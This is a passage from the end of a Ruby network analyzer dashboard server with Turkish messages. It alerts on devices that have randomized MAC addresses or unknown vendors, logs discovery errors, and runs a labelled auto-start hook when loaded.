              d[:hostname].nil? && (d[:vendor].nil? || d[:vendor] == 'Unknown' || d[:vendor].to_s.include?('Randomized'))
            end
            if unknown.any?
              push_alert(
                severity:       :low,
                title:          'Cihaz kimliği doğrulanamadı',
                detail:         "#{unknown.length} cihazın MAC adresi randomize / üretici bilinmiyor (örn. telefonlar)",
                recommendation: 'Detay için Network > Device Info panelini veya /api/devices/unknown kullanın'
              )
            end
          else
            add_network_event('auto_start_error', 'Ağ keşfi başarısız - platform: ' + NetworkAnalyzer::Portable.platform.to_s)
          end
        rescue => e
          puts "Auto-start error: #{e.message}"
          add_network_event('error', "Otomatik başlangıç hatası: #{e.message}")
        end
      end
    end

  end # class DashboardServer
end   # module NetworkAnalyzer

# ==========================================
# AUTO-START HOOK
# ==========================================
NetworkAnalyzer::DashboardServer.load_persisted_evidence!
NetworkAnalyzer::DashboardServer.auto_start
